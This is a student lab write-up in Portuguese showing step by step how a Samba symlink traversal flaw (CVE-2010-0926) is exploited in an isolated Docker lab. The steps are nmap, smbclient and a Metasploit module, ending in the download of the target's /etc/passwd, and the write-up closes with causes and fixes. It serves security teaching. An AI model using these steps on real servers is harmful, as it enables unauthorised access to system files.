# Samba Symlink Traversal (CVE-2010-0926)

Lab da disciplina de Segurança da Informação (Prof. Ramon Fontes), feito em dupla:
Herick Bruno Araujo Dantas de Lima e Marco Antonio Tomaz Belmiro de Souza.

## A ideia

O Samba é o serviço que compartilha pastas na rede, tipo a pasta compartilhada do Windows. No alvo, a pasta `tmp` está compartilhada, aceita escrita e não pede senha. Além disso, o Samba está configurado pra seguir atalhos (links simbólicos), mesmo quando o atalho aponta pra fora da pasta compartilhada.

Juntando as duas coisas: a gente cria dentro do `tmp` um atalho apontando pra raiz `/` do sistema e, entrando nele, consegue andar pelo computador inteiro do alvo, e não só pela pasta `tmp`.

Escolhemos essa porque é diferente das que vimos no capítulo 6 (vsFTPd, UnrealIRCd, PostgreSQL e brute force em SSH).

## Subindo o ambiente

O script da rede está em [`topologia.py`](topologia.py). Ele cria a Alice (alvo, 10.200.0.1) e o Chuck (atacante, 10.200.0.2).

```bash
docker pull ramonfontes/vulnerable
docker pull ramonfontes/seguranca
sudo python topologia.py
```

O script já abre um terminal no Chuck. Tudo daqui pra frente roda nele.

O `smbclient` não vinha na imagem, então tivemos que instalar:

```bash
apt update && apt install -y smbclient
```

## 1. Vendo o que está rodando na Alice

```bash
nmap -sV 10.200.0.1
```

```
139/tcp  open  netbios-ssn Samba smbd 3.0.20-Debian
445/tcp  open  netbios-ssn Samba smbd 3.0.20-Debian
```

A versão 3.0.20 é vulnerável.

## 2. Listando os compartilhamentos

```bash
smbclient -L //10.200.0.1 -N --option='client min protocol=NT1'
```

```
Anonymous login successful

        Sharename       Type      Comment
        ---------       ----      -------
        tmp             Disk      oh noes!
        opt             Disk
        IPC$            IPC       IPC Service
```

Aqui a gente travou um bom tempo. Sem o `--option='client min protocol=NT1'`, dava `protocol negotiation failed: NT_STATUS_CONNECTION_DISCONNECTED`. O motivo é que o smbclient novo desliga o SMB1 por padrão, e o Samba da Alice é antigo e só fala SMB1. Forçando o protocolo, conectou.

Outro tropeço: na primeira vez a gente escreveu o caminho com barra invertida (`\\10.200.0.1\tmp`) sem aspas, e o terminal "comeu" as barras. Com barra normal (`//`) funciona direto.

O que interessa é o `tmp`, que aceita escrita.

## 3. Criando o atalho com o Metasploit

```bash
msfconsole
```

```
use auxiliary/admin/smb/samba_symlink_traversal
set RHOSTS 10.200.0.1
set SMBSHARE tmp
run
```

```
[*] 10.200.0.1:445 - Connecting to the server...
[*] 10.200.0.1:445 - Trying to mount writeable share 'tmp'...
[*] 10.200.0.1:445 - Trying to link 'rootfs' to the root filesystem...
[*] 10.200.0.1:445 - Now access the following share to browse the root filesystem:
[*] 10.200.0.1:445 - \\10.200.0.1\tmp\rootfs\
```

O módulo criou dentro do `tmp` um atalho chamado `rootfs`, apontando pra `/`. O nome `rootfs` é só um rótulo ("root filesystem").

## 4. Entrando no sistema da Alice

```bash
smbclient //10.200.0.1/tmp -N --option='client min protocol=NT1'
```

Dentro do smbclient:

```
ls
cd rootfs
ls
cd etc
get passwd
exit
```

No `ls` do `tmp` já aparece o `rootfs`. Entrando nele, aparecem as pastas da raiz da Alice (`bin`, `etc`, `home`, `root`, `var`...), ou seja, a gente saiu da pasta `tmp`.

De volta no Chuck:

```bash
cat passwd
```

```
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/bin/sh
...
msfadmin:x:1000:1000:msfadmin,,,:/home/msfadmin:/bin/bash
postgres:x:108:117:PostgreSQL administrator,,,:/var/lib/postgresql:/bin/bash
user:x:1001:1001:just a user,111,,:/home/user:/bin/bash
```

Conseguimos ler o `/etc/passwd` da Alice sem senha nenhuma, por um compartilhamento que deveria mostrar só o `/tmp`.

## O que aconteceu com o /etc/shadow

A gente tentou pegar o `/etc/shadow` também, que é onde ficam as senhas:

```
get shadow
NT_STATUS_ACCESS_DENIED opening remote file \rootfs\etc\shadow
```

No começo achamos que era erro nosso. Depois entendemos: o atalho dá acesso ao caminho de qualquer arquivo, mas quem lê é o usuário anônimo do Samba (`nobody`). O `passwd` pode ser lido por todo mundo (permissão 644), por isso vazou. O `shadow` só o root lê (640), então o `nobody` foi barrado. A falha quebra o limite da pasta, mas as permissões do Linux continuam valendo.

## Por que a falha existe

- O `tmp` aceita escrita sem senha.
- O Samba está com `wide links = yes` (era o padrão na época), então segue atalhos que saem da pasta compartilhada.

Com as duas coisas, qualquer um cria um atalho pra `/` e enxerga o sistema todo. É um path traversal usando link simbólico.

## Como corrigir

- `wide links = no` no `smb.conf`, pra o Samba parar de seguir atalhos pra fora da pasta.
- `unix extensions = no`.
- Tirar o acesso anônimo com escrita do `tmp` e exigir senha.
- Atualizar o Samba.
- Liberar as portas 139/445 só pra quem realmente usa.

Só desligar o `wide links` e fechar o acesso anônimo ao `tmp` já resolve o que a gente fez.

## Referências

- CVE-2010-0926
- Rapid7, Metasploitable 2 Exploitability Guide
- Módulo `auxiliary/admin/smb/samba_symlink_traversal`
